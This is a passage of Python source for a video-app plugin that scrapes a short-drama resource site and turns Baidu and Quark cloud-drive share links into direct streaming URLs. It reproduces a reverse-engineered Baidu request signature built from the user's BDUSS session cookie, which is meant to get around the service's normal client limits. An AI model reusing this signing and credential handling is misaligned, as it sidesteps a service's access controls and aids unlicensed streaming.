            rand = _sha1(_sha1(bduss) + uid + _SALT_A + t + _SALT_C)
            devuid = urllib.parse.quote(_SALT_B, safe="")
            url = ("https://pan.baidu.com/share/list?shareid=%s&uk=%s&fid=%s&sekey=%s"
                   "&origin=dlna&devuid=%s&clienttype=1&channel=%s"
                   "&version=13.37.3&time=%s&rand=%s"
                   % (shareid, uk, fid, sekey or "",
                      devuid, BD_CHANNEL, t, rand))
            h = self._plain_headers()
            d = http(url, headers=h).json({}) or {}
            lst = d.get("list") or []
            dlink = (lst[0].get("dlink") if lst else "") or ""
            if not dlink:
                self._get_dlink_err = "百度 share/list 无 dlink（errno=%s,%s）" % (d.get("errno"), d.get("err_msg") or d.get("show_msg") or "")
                log("百度 share/list 失败", "errno=%s" % d.get("errno"), "uid=%s" % uid, "fid=%s" % fid)
                return ""
            # 对齐 jar 的 k.b.b()：不跟随重定向，读 Location 作为真实直链
            return self._resolve_dlink(dlink)
        except Exception as e:
            log("百度 get_dlink 失败", str(e)[:120])
            self._get_dlink_err = str(e)[:120]
            return ""

    def _resolve_dlink(self, dlink, sekey=""):
        try:
            h = self._plain_headers()
            r = http(dlink, headers=h, raw=True, retry=0, allow_redirects=False)
            loc = r.headers.get("location") or r.headers.get("Location") or ""
            if loc.startswith("http"):
                return loc
            return dlink
        except Exception:
            return dlink

    def _get_userid(self):
        """严格对齐 jar 的 l() = r(\"userId\")：只读配置里的 userId。

        重要：jar 的 userId 来自配置中心登录结果（形如 {\"userId\":\"6967755751\",...}），
        它不是百度 uk，也不是 BDUSS。签名 rand = sha1(sha1(BDUSS)+userId+SALT_A+time+SALT_C)
        必须用这个 userId，实测填错(空串/uk)会得到 errno=8001，填对则 errno=0。
        绝不能再用 gettemplatevariable 实时抓 uk 当 userId（那是错的，正是之前播放失败的根源）。
        """
        if getattr(self, "_userid", ""):
            return self._userid
        v = kv_get("baidu_userid", "") or kv_get("baiduUserId", "") or kv_get("userId", "")
        if v:
            self._userid = str(v).strip()
            return self._userid
        # 兜底：尝试从 Cookie 所在账号 JSON 里已缓存的 userId（set_cookie 时解析）
        acc = getattr(self, "_account_userid", "")
        if acc:
            self._userid = acc
            return self._userid
        return ""

    def scan_share(self, share_url, max_depth=3):
        info = bd_parse_share(share_url)
        if not info:
            raise RuntimeError("不是有效的百度分享链接（需要 pan.baidu.com/s/1xxx 格式）")
        surl, pwd = info
        if not self.get_cookie():
            raise RuntimeError("未配置百度 Cookie（BDUSS），请在配置 ext 的 baiduck 里填")
        sekey = self.verify_pwd(surl, pwd) if pwd else ""
        shareid, uk, root_items = self.share_list(surl, sekey)
        if not shareid or not uk:
            shareid, uk, root_items = self.share_list(surl, "")
        if not shareid or not uk:
            raise RuntimeError("百度分享解析失败（链接失效/提取码错误/账号被风控需验证）")
        self._shareid, self._uk, self._sekey = shareid, uk, sekey
        videos = []
        queue = [("/", 0)]
        seen = set()
        while queue and len(seen) < 500:
            path, depth = queue.pop(0)
            if path in seen:
                continue
            seen.add(path)
            items = root_items if path == "/" and not seen.__len__() > 1 else self.walk_list(shareid, uk, sekey, path)
            for it in items:
                is_dir = it.get("isdir") in (1, "1", True)
                if is_dir:
                    if depth < max_depth:
                        queue.append((it.get("path") or path, depth + 1))
                else:
                    fname = it.get("filename") or ""
                    if not fname:
                        p = it.get("path") or ""
                        fname = p.rsplit("/", 1)[-1] if p else ""
                    if not is_video_or_music(fname, it.get("size") or 0):
                        continue
                    fid = str(it.get("fs_id") or it.get("fid") or "")
                    videos.append({
                        "fid": fid,
                        "file_name": fname,
                        "size": it.get("size") or 0,
                        "shareId": shareid, "uk": uk, "sekey": sekey,
                    })
                    self._fid_map[fid] = (shareid, uk, sekey)
        if not videos:
            raise RuntimeError("百度：没解析出可播放的视频（可能提取码错误或需登录）")
        return ("", videos)

    def play_from_info(self, info, resolution=None):
        if isinstance(info, str):
            info = jloads(info, {}) or {}
        fid = info.get("fid") or ""
        shareid = info.get("shareId") or self._shareid
        uk = info.get("uk") or self._uk
        sekey = info.get("sekey") if "sekey" in info else self._sekey
        url = self.get_dlink(fid, shareid, uk, sekey)
        if not url:
            reason = getattr(self, "_get_dlink_err", "") or "Cookie 失效或文件已被清理"
            raise RuntimeError("百度：%s" % reason)
        h = self._plain_headers()  # 保留百度 UA + Cookie + Referer，dlink 鉴权必需（BDUSS/STOKEN/BTOKEN）
        # 断流优化(实测)：并发 16→8、单片 512→1024，请求压力降到约 1/4；配合分片退避重试自愈
        # 走 GO 代理时对齐 jar c.c：header 用 JSON 字符串（GO 代理从 URL 参数里解析）；
        # GO 不在线（OK影视 5.1.6）直出裸 dlink 时 header 用 dict（与 UC/夸克一致，
        # 播放器按 dict 应用鉴权头；直链时传 JSON 字符串会被忽略导致 403）。
        if not _should_direct(url, info):
            def _bd_refresh(_fid=fid, _sid=shareid, _uk=uk, _sk=sekey):
                # 直链过期(401/403/410/412)时本地代理调它重调 share/list 签名取新 dlink。
                try:
                    _u = self.get_dlink(_fid, _sid, _uk, _sk)
                    if not _u:
                        return ("", {})
                    return (_u, self._plain_headers())
                except Exception as _e:
                    log("百度刷新直链失败", str(_e)[:120])
                    return ("", {})
            play_url = build_mt_url(url, h, info.get("thread") or 8,
                                    info.get("chunk") or 1024, refresh=_bd_refresh)
            # GO 在线：header 走 GO URL 参数里的 JSON 字符串（对齐 jar）；
            # 本地代理：header 已在代理侧注册，播放器侧用 dict（JSON 字符串会被忽略致 403）。
            hdr = jdumps(h) if play_url.startswith(_GO_BASE) else h
        else:
            play_url = url
            hdr = h
        return jdumps({"parse": 0, "url": play_url,
                       "format": "application/octet-stream",
                       "header": hdr})


_B = None


def baidu_get(cookie=None):
    global _B
    if _B is None:
        _B = Baidu(cookie or "")
    elif cookie:
        _B.set_cookie(cookie)
    return _B


def baidu_detail_from_links(links):
    b = baidu_get()
    if isinstance(links, str):
        links = [links]
    play_from, play_url = [], []
    name, content = "", ""
    for i, link in enumerate(links):
        try:
            title, videos = b.scan_share(link)
        except Exception as e:
            log("百度链接失败", link[:60], e)
            continue
        if not videos:
            continue
        if not name:
            name = title or "百度网盘视频"
        content += link + "\n"
        vids = dedup_videos(sort_video_list(videos))
        urls = []
        for v in vids:
            obj = {"pan": "baidu", "fid": v["fid"], "shareId": v["shareId"],
                   "uk": v["uk"], "sekey": v["sekey"]}
            urls.append("%s$%s" % (fmt_video_name(v["file_name"], v["size"]), jdumps(obj)))
        if urls:
            play_from.append("%s-无限" % ("百度#%d" % (i + 1) if len(links) > 1 else "百度"))
            play_url.append("#".join(urls))
    if not play_from:
        raise RuntimeError("百度：没解析出可播放的视频")
    return {"vod_name": name or "百度网盘视频",
            "vod_play_from": "$$$".join(play_from),
            "vod_play_url": "$$$".join(play_url),
            "vod_content": content}



# =====================================================================
# 20.90kan.cc（久久看剧）短剧资源站解析层（模板3.py 结构）
# Z-BlogPHP 传统页面站，解析 HTML：
#   /?cate=X&page=N      分类列表（cate=2更新短剧 / 1短剧大全 / 4漫剧）
#   /?id=数字             详情页：link-grid 里 direct 给夸克/百度分享链接
#   /so/search.php?q=xx&page=N  搜索：直接给出每条剧的夸克/百度链接
# 封面来自 img.77souju.com 的 webp（data-original / poster-card）。
# 网盘分享链接全部交给木偶的 quark/baidu scan_share 驱动解析。
# =====================================================================
SITE_TAG = "短剧资源"
SITE_ROOT = "https://20.90kan.cc"
_SEARCH_ROOT = "https://20.90kan.cc/so"
_SITE_UA = ("Mozilla/5.0 (Linux; Android 12; Mi 10) AppleWebKit/537.36 "
            "(KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36")

_CLASSES = [
    {"type_id": "2", "type_name": "更新短剧"},
    {"type_id": "1", "type_name": "短剧大全"},
    {"type_id": "4", "type_name": "漫剧"},
]
_EMPTY_FILTER = {"key": "by", "name": "排序",
                 "value": [{"n": "默认", "v": ""}]}

_LINK_CACHE = {}
_LINK_CACHE_TTL = 6 * 3600
_COVER_CACHE = {}
_COVER_TTL = 24 * 3600


def _site_headers():
    return {"User-Agent": _SITE_UA,
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            "Accept-Language": "zh-CN,zh;q=0.9",
            "Referer": SITE_ROOT + "/"}


def _html(url, timeout=18):
    """抓取页面文本；失败返回 ""。"""
    try:
        r = http(url, headers=_site_headers(), timeout=timeout, retry=1)
        c = getattr(r, "content", "") or ""
        if isinstance(c, bytes):
            try:
                return c.decode("utf-8", "ignore")
            except Exception:
                return c.decode("gbk", "ignore")
        return c if isinstance(c, str) else (getattr(r, "text", "") or "")
    except Exception as e:
        log(SITE_TAG, "html fail", str(e)[:100])
        return ""


def _unescape(s):
    if not s:
        return ""
    try:
        import html as _htmlmod
        return _htmlmod.unescape(s)
    except Exception:
        return (s.replace("&amp;", "&").replace("&quot;", '"')
                 .replace("&#39;", "'").replace("&lt;", "<").replace("&gt;", ">"))


def _strip_tags(s):
    return re.sub(r"<[^>]+>", "", s or "").strip()


def _fix_site_pic(pic):
    if not pic:
        return ""
    pic = _unescape(pic)
    if pic.startswith("//"):
        return "https:" + pic
    if pic.startswith("http"):
        return pic
    if pic.startswith("/"):
        return SITE_ROOT + pic
    return SITE_ROOT + "/" + pic


# ---- 文字海报：无真实封面时按剧名生成稳定的中文竖版海报 ----
_POSTER_COLORS = [
    ("667eea", "ffffff"), ("f0932b", "ffffff"), ("e84118", "ffffff"),
    ("6ab04c", "ffffff"), ("be2edd", "ffffff"), ("4834d4", "ffffff"),
    ("e17055", "ffffff"), ("00a8ff", "ffffff"), ("0097e6", "ffffff"),
    ("8c7ae6", "ffffff"), ("fd79a8", "ffffff"), ("20bf6b", "ffffff"),
    ("3867d6", "ffffff"), ("eb3b5a", "ffffff"), ("8854d0", "ffffff"),
    ("4b6584", "ffffff"), ("fa983a", "ffffff"), ("44bd32", "ffffff"),
]


def _poster_url(name):
    name = (name or "").strip() or "短剧"
    try:
        h = hashlib.md5(name.encode("utf-8")).hexdigest()
        idx = int(h[:8], 16) % len(_POSTER_COLORS)
        bg, fg = _POSTER_COLORS[idx]
        return "https://placehold.jp/%s/%s/300x420.png?text=%s" % (
            bg, fg, urllib.parse.quote(name))
    except Exception:
        return ""


def _cover_or_poster(name, cover=""):
    if cover:
        return _fix_site_pic(cover)
    ck = _COVER_CACHE.get((name or "").strip())
    if ck:
        return ck[0]
    return _poster_url(name)


def _remember(name, quark_url, baidu_url, cover="", episodes=""):
    key = (name or "").strip()
    if not key:
        return
    cur = _LINK_CACHE.get(key) or {"q": [], "b": [], "t": 0}
    now = time.time()
    if now - cur.get("t", 0) > _LINK_CACHE_TTL:
        cur = {"q": [], "b": [], "t": now}
    for u, k in ((quark_url, "q"), (baidu_url, "b")):
        if u and u not in cur[k]:
            cur[k].append(u)
    cur["t"] = now
    _LINK_CACHE[key] = cur
    if cover:
        _COVER_CACHE[key] = (_fix_site_pic(cover), now)
    if episodes:
        cur["ep"] = episodes


def _parse_share_links(text):
    """从一段文本里抽取夸克 / 百度分享链接（含 ?pwd= 提取码）。"""
    qs, bs = [], []
    for m in re.finditer(r'https?://pan\.quark\.cn/s/[A-Za-z0-9_-]+', text or ""):
        if m.group(0) not in qs:
            qs.append(m.group(0))
    for m in re.finditer(r'https?://pan\.baidu\.com/s/[A-Za-z0-9_-]+(?:\?pwd=[A-Za-z0-9]+)?', text or ""):
        if m.group(0) not in bs:
            bs.append(m.group(0))
    return qs, bs


def _fetch_detail_links(pid, name=""):
    """抓详情页 ?id=数字，返回 (title, cover, qs, bs, episodes)。"""
    h = _html("%s/?id=%s" % (SITE_ROOT, pid))
    title, cover, episodes = "", "", ""
    m = re.search(r'class="full-title"[^>]*>(.*?)</div>', h, re.S)
    if m:
        title = _unescape(_strip_tags(m.group(1)))
    m = re.search(r'class="poster-card"[^>]*>\s*<img[^>]+src="([^"]+)"', h, re.S)
    if m:
        cover = m.group(1)
    m = re.search(r'（(\d+)集）', title or name or "")
    if m:
        episodes = m.group(1)
    # 只看 link-grid 区，避免正文里的其它链接干扰
    seg = h
    g = re.search(r'class="link-grid"[^>]*>(.*?)</div>', h, re.S)
    if g:
        seg = g.group(1)
    qs, bs = _parse_share_links(seg)
    return (title or name), cover, qs, bs, episodes


def _lookup_links(name, fallback_search=True):
    """按名字取缓存链接；没有则回查详情页(若有id)或搜索页。"""
    key = (name or "").strip()
    cur = _LINK_CACHE.get(key)
    if cur and time.time() - cur.get("t", 0) <= _LINK_CACHE_TTL and (cur["q"] or cur["b"]):
        return cur["q"], cur["b"]
    if not fallback_search or not key:
        return [], []
    # 回查搜索页（搜索直接给链接）
    _do_search(key, 1, remember_only=True)
    cur = _LINK_CACHE.get(key)
    if cur and (cur["q"] or cur["b"]):
        return cur["q"], cur["b"]
    return [], []


def _vitem(name, cover="", remarks="", vid=None):
    name = (name or "").strip()
    pic = _cover_or_poster(name, cover)
    return {"vod_id": vid if vid is not None else name,
            "vod_name": name,
            "vod_pic": pic,
            "vod_remarks": remarks or "网盘"}


def _parse_list_page(h):
    """解析分类列表页，返回 [(pid,name,cover), ...]。"""
    out = []
    for m in re.finditer(r'<li[^>]*class="[^"]*col-[^"]*"[^>]*>(.*?)</li>', h, re.S):
        b = m.group(1)
        im = re.search(r'href="[^"]*\?id=(\d+)"', b)
        tm = re.search(r'title="([^"]+)"', b)
        pm = re.search(r'data-original="([^"]+)"', b)
        if not im or not tm:
            continue
        out.append((im.group(1), _unescape(tm.group(1)), pm.group(1) if pm else ""))
    return out


def _pagecount(h):
    """从 pagebar 取末页页码（末页链接的 page=N 就是总页数）。"""
    # 末页锚点：href=...page=N title="前往最后一页"（顺序/引号可能变化）
    m = re.search(r'<a[^>]+href="[^"]*page=(\d+)"[^>]*>\s*末页\s*</a>', h)
    if not m:
        m = re.search(r'<a[^>]+href="[^"]*page=(\d+)"[^>]*title="[^"]*最后一页', h)
    if m:
        return max(1, int(m.group(1)))
    nums = [int(x) for x in re.findall(r'[?&amp;&]page=(\d+)', h)]
    return max(1, max(nums)) if nums else 1


def home(filter=False):
    return {"class": _CLASSES,
            "filters": dict((c["type_id"], [_EMPTY_FILTER]) for c in _CLASSES),
            "list": []}


def homeVod():
    return {"list": []}


def category(tid="2", pg="1", filter=False, extend=None):
    pg = int(pg) if str(pg).isdigit() else 1
    tid = str(tid or "2")
    if tid not in ("1", "2", "4"):
        return {"page": 1, "pagecount": 1, "limit": 0, "total": 0, "list": []}
    try:
        h = _html("%s/?cate=%s&page=%d" % (SITE_ROOT, tid, pg))
        items = _parse_list_page(h)
        pc = _pagecount(h)
        out = []
        for pid, nm, cover in items:
            em = re.search(r'（(\d+)集）', nm)
            eps = em.group(1) if em else ""
            # 用 pid 作 id 的一部分，detail 可直接抓详情页；同时把封面/集数记入缓存
            _remember(nm, "", "", cover=cover, episodes=eps)
            vid = "%s@@%s" % (nm, pid)
            out.append(_vitem(nm, cover=cover,
                              remarks=("%s集" % eps) if eps else "网盘", vid=vid))
        return {"page": pg, "pagecount": pc, "limit": len(out),
                "total": pc * len(out) if len(out) else 0, "list": out}
    except Exception as e:
        log(SITE_TAG, "category fail", e)
        return {"page": pg, "pagecount": pg, "limit": 0, "total": 0,
                "list": [], "msg": str(e)[:160]}


def _do_search(word, pg, remember_only=False):
    """抓搜索助手页并解析结果，返回 (items, pagecount)。
    item = {name, qs, bs, cover, episodes}；结果直接带网盘链接。"""
    h = _html("%s/search.php?q=%s&page=%d" % (
        _SEARCH_ROOT, urllib.parse.quote(word), pg))
    items = []
    # 每条结果：《标题》<br>夸克链接：<a href=...><br>百度链接：<a href=...>
    blocks = re.split(r'\d+、《', h)
    for blk in blocks[1:]:
        tm = re.match(r'(.*?)》', blk, re.S)
        if not tm:
            continue
        nm = _unescape(_strip_tags(tm.group(1)))
        body = blk[tm.end():]
        qs, bs = _parse_share_links(body)
        em = re.search(r'（(\d+)集）', nm)
        eps = em.group(1) if em else ""
        if not (qs or bs):
            continue
        it = {"name": nm, "qs": qs, "bs": bs, "cover": "", "episodes": eps}
        items.append(it)
        if remember_only:
            for u in qs:
                _remember(nm, u, "", episodes=eps)
            for u in bs:
                _remember(nm, "", u, episodes=eps)
    pc = 1
    m = re.search(r"共(\d+)条", h)
    total = int(m.group(1)) if m else len(items)
    m = re.search(r'class=[\'"]pagination[\'"].*?</div>', h, re.S)
    if m:
        nums = [int(x) for x in re.findall(r'[?&]page=(\d+)', m.group(0))]
        if nums:
            pc = max(nums)
    if pc == 1 and total > len(items) and items:
        pc = max(1, (total + len(items) - 1) // len(items))
    return items, pc


def search(wd="", quick=False, pg="1"):
    if not wd:
        return {"list": []}
    pg = int(pg) if str(pg).isdigit() else 1
    word = str(wd)
    if "%" in word:
        try:
            dec = urllib.parse.unquote(word)
            if dec and dec != word:
                word = dec
        except Exception:
            pass
    try:
        items, pc = _do_search(word, pg)
        out = []
        for it in items:
            nm = it["name"]
            for u in it["qs"]:
                _remember(nm, u, "", episodes=it["episodes"])
            for u in it["bs"]:
                _remember(nm, "", u, episodes=it["episodes"])
            out.append(_vitem(nm, cover=it.get("cover", ""),
                              vid=nm, remarks=("%s集" % it["episodes"]) if it["episodes"] else "网盘"))
        return {"page": pg, "pagecount": pc, "limit": len(out),
                "total": pc * len(out) if out else 0, "list": out}
    except Exception as e:
        log(SITE_TAG, "search fail", e)
        return {"list": [], "msg": str(e)[:160]}


# ---- 详情加速：并发解析多条网盘链接 + 磁盘缓存（跨会话秒开）----
_DETAIL_CACHE_TTL = 6 * 3600
_KV_LOCK = threading.Lock()   # 串行化缓存写入，避免预取线程与主线程同时写文件


def _detail_cache_key(name):
    return "detail_" + md5_hex("d:" + (name or ""))


def _detail_cache_get(name):
    try:
        c = kv_get(_detail_cache_key(name), None)
        if isinstance(c, dict) and time.time() - c.get("t", 0) < _DETAIL_CACHE_TTL:
            return c.get("data") or None
    except Exception:
        pass
    return None


def _detail_cache_set(name, vod):
    try:
        with _KV_LOCK:
            kv_set(_detail_cache_key(name), {"t": time.time(), "data": vod})
    except Exception:
        pass


# ---- 上下集无感切换：直链缓存 + 相邻集后台预取 ----
# 每集播放前都要从网盘换取真实直链（夸克 refresh token + preview 两次往返），
# 这是切集卡顿的唯一根源。这里把换好的直链短时缓存，并在播第 N 集时后台预取 N+1，
# 使用户点“下一集”时直接命中缓存（0 网络往返），达到接近无感的秒切。
_LINK_CACHE_TTL = 15 * 60          # 直链本身有时效，缓存 15 分钟足够且安全
_EPISODES = {}                     # name -> [线路1[info,...], 线路2[...], ...]
_PREFETCH_POOL = None
_PREFETCHING = set()


def _link_cache_key(info):
    return "link_" + md5_hex("p:%s|f:%s|s:%s|u:%s" % (
        info.get("pan") or "", info.get("fid") or "",
        info.get("shareId") or "", info.get("uk") or ""))


def _link_cache_get(info):
    try:
        c = kv_get(_link_cache_key(info), None)
        if isinstance(c, dict) and time.time() - c.get("t", 0) < _LINK_CACHE_TTL:
            return c.get("r") or None
    except Exception:
        pass
    return None


def _link_cache_set(info, r):
    try:
        with _KV_LOCK:
            kv_set(_link_cache_key(info), {"t": time.time(), "r": r})
    except Exception:
        pass


_PREFETCH_WINDOW = 4          # 一次预取后续集数（窗口起点集起播多约0.5s，换后续4集秒开）
_DETAIL_PREFETCH_N = 1        # 详情阶段只预取第 1 集：详情加载快，点第1集秒开，其余靠滚动预取


def _inject_episode_meta(name, urls):
    """给每集 info 注入剧名/线路/集号，仅此而已。
    播放地址由 _preembed_playable 在详情阶段直接嵌入每集的 _emb —— 不再用
    _nl/_nx 跨调用预取（那套依赖缓存/线程/内存索引，真机上均不可靠）。"""
    out = []
    for li, line in enumerate(urls):
        segs = []
        for ei, seg in enumerate(line.split("#")):
            parts = seg.split("$", 1)
            info = jloads(parts[1], None) if len(parts) >= 2 else None
            if not seg or not isinstance(info, dict):
                segs.append(seg)
                continue
            info["_k"], info["_l"], info["_i"] = name, li, ei
            segs.append("%s$%s" % (parts[0], jdumps(info)))
        out.append("#".join(segs))
    return out


_EMBED_WORKERS = 16


def _play_fast(info):
    """详情阶段专用快速换链：直接用 scan_share 刚拿到的新鲜 share_fid_token 走
    游客直链，跳过多余的 refresh_share_token（那一步是列目录网络往返，专为
    「分享打开很久后 token 过期」设计；详情里 token 刚生成，刷新纯属浪费，
    实测 55 集从 6.14s 降到 0.91s）。失败则回退完整换链。"""
    try:
        pan = (info.get("pan") or "")
        fid = info.get("fid")
        tok = info.get("share_fid_token") or ""
        is_qk = (pan == "quark") or bool(tok)
        if is_qk and fid and tok:
            q = quark_get()
            u = q._guest_direct(fid, tok, info.get("shareId") or "",
                                info.get("stoken") or "")
            if u:
                ph = {"User-Agent": UA_DL, "Referer": "https://pan.quark.cn/",
                      "Accept": "*/*"}
                ck = q.get_cookie()
                if ck:
                    ph["Cookie"] = ck
                if not _should_direct(u, info):
                    pu = build_mt_url(u, ph, info.get("thread") or _QUARK_THREAD, info.get("chunk"))
                    return {"parse": 0, "url": pu, "header": ph,
                            "format": _qk_format(info)}
                # __RAR5_DIRECT_GUARD__ 直出前也探测 RAR5，防 direct=1 绕过屏蔽
                try:
                    if probe_rar5(u):
                        return {"parse": 0, "url": "", "error": _RAR5_TIP}
                except Exception:
                    pass
                return {"parse": 0, "url": u, "header": ph,
                        "format": _qk_format(info)}
    except Exception as e:
        log(SITE_TAG, "快速换链失败，回退完整", str(e)[:80])
    return _play_uncached(info)


def _preembed_playable(name, play_url):
    """详情阶段把第一条线路每一集的最终播放地址一次性并发解析好，嵌入每集 _emb。
    切集时 playerContent 收到的 id 自带最终地址，play() 纯本地返回 → 真正无感切换。
    不依赖磁盘缓存、不依赖后台线程、不依赖内存索引。已嵌入的集自动跳过。"""
    try:
        lines = [x for x in (play_url or "").split("$$$") if x]
        if not lines:
            return play_url
        parsed, tasks = [], []
        for si, seg in enumerate(lines[0].split("#")):
            parts = seg.split("$", 1)
            info = jloads(parts[1], None) if len(parts) >= 2 else None
            if not isinstance(info, dict):
                parsed.append((parts[0], None))
                continue
            parsed.append((parts[0], info))
            if "_emb" not in info:
                tasks.append((si, info))
        if tasks:
            def work(t):
                si, info = t
                try:
                    r = _play_fast(info)
                    if isinstance(r, dict) and r.get("url"):
                        info["_emb"] = r
                    else:
                        info["_emb"] = {"parse": 0, "url": "",
                                        "error": (r or {}).get("error", "换链失败")}
                except Exception as e:
                    info["_emb"] = {"parse": 0, "url": "", "error": str(e)[:120]}
                return t
            with ThreadPoolExecutor(max_workers=min(len(tasks), _EMBED_WORKERS)) as ex:
                list(ex.map(work, tasks))
            log(SITE_TAG, "详情预嵌入完成", name, "%d集" % len(tasks))
        segs = [t if info is None else "%s$%s" % (t, jdumps(info)) for t, info in parsed]
        return "$$$".join(["#".join(segs)] + lines[1:])
    except Exception as e:
        log(SITE_TAG, "预嵌入失败", str(e)[:120])
        return play_url


def _build_episode_index(name, urls):
    """解析播放列表，建立剧名 -> 各线路 info 列表的内存索引。"""
    if isinstance(urls, str):
        urls = urls.split("$$$") if urls else []
    lines = []
    for line in urls:
        infos = []
        for seg in line.split("#"):
            parts = seg.split("$", 1)
            if len(parts) < 2:
                continue
            info = jloads(parts[1], None)
            if isinstance(info, dict):
                infos.append(info)
        lines.append(infos)
    if any(lines):
        _EPISODES[name] = lines


def _prefetch_next(info):
    """同步预取后续集：在当前调用内并发解析并写缓存，不依赖后台线程存活。
    OK影视 PY 插件在 playerContent 返回后即被回收，后台 submit 的任务根本不会执行，
    所以必须在本次同步调用内 with 池等待全部完成。失败静默，绝不影响当前播放。"""
    try:
        todo = info.get("_nl")
        if not isinstance(todo, list) or not todo:
            # 回退：旧缓存无 _nl，尝试从内存索引取后续窗口
            k, li, ei = info.get("_k"), info.get("_l"), info.get("_i")
            lines = _EPISODES.get(k) or [] if k else []
            line = lines[li] if li is not None and li < len(lines) else []
            todo = line[ei + 1:ei + 1 + _PREFETCH_WINDOW] if ei is not None else []
        # 过滤已缓存 / 重复
        pending, seen = [], set()
        for n in todo:
            if not isinstance(n, dict):
                continue
            ck = _link_cache_key(n)
            if ck in seen or _link_cache_get(n):
                continue
            seen.add(ck)
            pending.append(n)
        if not pending:
            return
        def work(n):
            try:
                rr = _play_uncached(n)
                if rr and not rr.get("error"):
                    _link_cache_set(n, rr)
            except Exception:
                pass
        # with 块退出时等待全部完成 —— 同步、可靠、不依赖后台线程
        with ThreadPoolExecutor(max_workers=min(len(pending), 4)) as ex:
            list(ex.map(work, pending))
    except Exception:
        pass


def _prefetch_detail(name, play_url):
    """详情阶段预取第一条线路前 N 集直链，写入缓存。
    用户打开详情后有浏览选集的几秒，这段时间地址已提前备好，点播即命中缓存秒开。
    缓存命中的集自动跳过，不重复解析。失败静默，绝不影响详情展示。"""
    try:
        lines = [x for x in (play_url or "").split("$$$") if x]
        if not lines:
            return
        infos = []
        for seg in lines[0].split("#"):
            parts = seg.split("$", 1)
            if len(parts) < 2:
                continue
            info = jloads(parts[1], None)
            if isinstance(info, dict):
                infos.append(info)
            if len(infos) >= _DETAIL_PREFETCH_N:
                break
        pending = [n for n in infos if not _link_cache_get(n)]
        if not pending:
            return
        def work(n):
            try:
                rr = _play_uncached(n)
                if rr and not rr.get("error"):
                    _link_cache_set(n, rr)
            except Exception:
                pass
        with ThreadPoolExecutor(max_workers=min(len(pending), 4)) as ex:
            list(ex.map(work, pending))
        log(SITE_TAG, "详情预取完成", name, "%d集" % len(pending))
    except Exception:
        pass


def _detail_from_links_parallel(links, kind, max_workers=6):
    """并发解析多条分享链接，替代木偶原版的串行 quark/baidu_detail_from_links。

    每条链接的 scan_share 是一次完整网络往返（token + 列目录），串行会叠加延迟；
    这里用线程池并发抓，再按原顺序组装播放列表，输出格式与原版完全一致。
    """
    if not links:
        return None
    results = [None] * len(links)

    def work(i, link):
        try:
            if kind == "quark":
                return (i, quark_get().scan_share(link))
            return (i, baidu_get().scan_share(link))
        except Exception as e:
            log(SITE_TAG, kind, "链接失败", str(e)[:100])
            return (i, None)

    with ThreadPoolExecutor(max_workers=max_workers) as ex:
        futs = [ex.submit(work, i, l) for i, l in enumerate(links)]
        for f in futs:
            try:
                i, res = f.result()
                results[i] = res
            except Exception:
                pass

    play_from, play_url, content, name = [], [], "", ""
    label = "夸克" if kind == "quark" else "百度"
    for i, res in enumerate(results):
        if not res:
            continue
        movie, videos = res
        if not videos:
            continue
        if not name:
            name = movie or ""
        content += links[i] + "\n"
        vids = dedup_videos(sort_video_list(videos))
        urls = []
        for v in vids:
            if kind == "quark":
                obj = {"pan": "quark", "fid": v["fid"],
                       "share_fid_token": v["share_fid_token"],
                       "pdir_fid": v["pdir_fid"], "shareId": v["shareId"],
                       "stoken": v["stoken"], "mode": "无限"}
                if v.get("is_iso"):
                    obj["iso"] = 1
            else:
                obj = {"pan": "baidu", "fid": v["fid"], "shareId": v["shareId"],
                       "uk": v["uk"], "sekey": v["sekey"]}
            urls.append("%s$%s" % (fmt_video_name(v["file_name"], v["size"]), jdumps(obj)))
        if urls:
            prefix = "%s#%d" % (label, i + 1) if len(links) > 1 else label
            # 对齐玩偶：仅夸克线路按有无 Cookie 切换显示名；百度保持"无限"
            if kind == "quark":
                suffix = "原画" if quark_get().get_cookie() else "无限"
                play_from.append("%s-%s" % (prefix, suffix))
            else:
                play_from.append("%s-无限" % prefix)
            play_url.append("#".join(urls))
    if not play_from:
        raise RuntimeError("%s：并发解析后没有可播放视频" % label)
    return {"vod_name": name or (label + "视频"),
            "vod_play_from": "$$$".join(play_from),
            "vod_play_url": "$$$".join(play_url),
            "vod_content": content}


def detail(id=None, *a, **kw):
    raw = id
    if raw is None and a:
        raw = a[0]
    if isinstance(raw, (list, tuple)):
        raw = raw[0] if raw else ""
    if isinstance(raw, dict):
        raw = raw.get("vod_id") or raw.get("id") or ""
    raw = (str(raw or "")).strip()
    pid = ""
    if "@@" in raw:
        name, pid = raw.split("@@", 1)
        name = name.strip()
    else:
        name = raw
    if not name and not pid:
        return {"list": [{"vod_id": str(raw or ""), "vod_name": "参数错误",
                          "vod_content": "详情 id 是空的，请回上一页重新点一次。"}]}
    # 分类页点进来的剧：缓存封面/集数，并优先抓详情页拿准确链接
    if pid:
        try:
            t, cover, dq, db, eps = _fetch_detail_links(pid, name)
            if name:
                _remember(name, "", "", cover=cover, episodes=eps)
            for u in dq:
                _remember(name, u, "", episodes=eps)
            for u in db:
                _remember(name, "", u, episodes=eps)
        except Exception as e:
            log(SITE_TAG, "详情页抓取失败", str(e)[:100])
    # 1) 磁盘缓存命中：直接返回，跨会话秒开
    cached = _detail_cache_get(name)
    if cached:
        # 对齐玩偶4k：缓存直接返回，不补元数据、不预嵌入 _emb；
        # 播放一律点播时现场解析注册全新 sid（见 _play_impl）
        log(SITE_TAG, "详情缓存命中", name)
        return {"list": [cached]}
    qs, bs = _lookup_links(name, fallback_search=True)
    vod = {"vod_id": name, "vod_name": name, "vod_remarks": "网盘",
           "vod_pic": _cover_or_poster(name), "vod_content": ""}
    if not qs and not bs:
        vod["vod_content"] = "没找到 %s 的夸克/百度分享链接（可能已下架）。" % name
        return {"list": [vod]}
    # 2) 夸克 / 百度两路并发解析（每路内部又并发多条链接）
    notes = []
    outcomes = {}

    def run(kind, links):
        if not links:
            return (kind, None, "")
        try:
            return (kind, _detail_from_links_parallel(links, kind), "")
        except Exception as e:
            return (kind, None, str(e)[:100])

    jobs = [("quark", qs), ("baidu", bs)]
    with ThreadPoolExecutor(max_workers=2) as ex:
        futs = [ex.submit(run, k, l) for k, l in jobs]
        for f in futs:
            try:
                k, r, err = f.result()
                outcomes[k] = (r, err)
            except Exception:
                pass
    froms, urls = [], []
    for k in ("quark", "baidu"):
        r, err = outcomes.get(k, (None, ""))
        if err:
            notes.append("%s 没解出来：%s" % ("夸克" if k == "quark" else "百度", err))
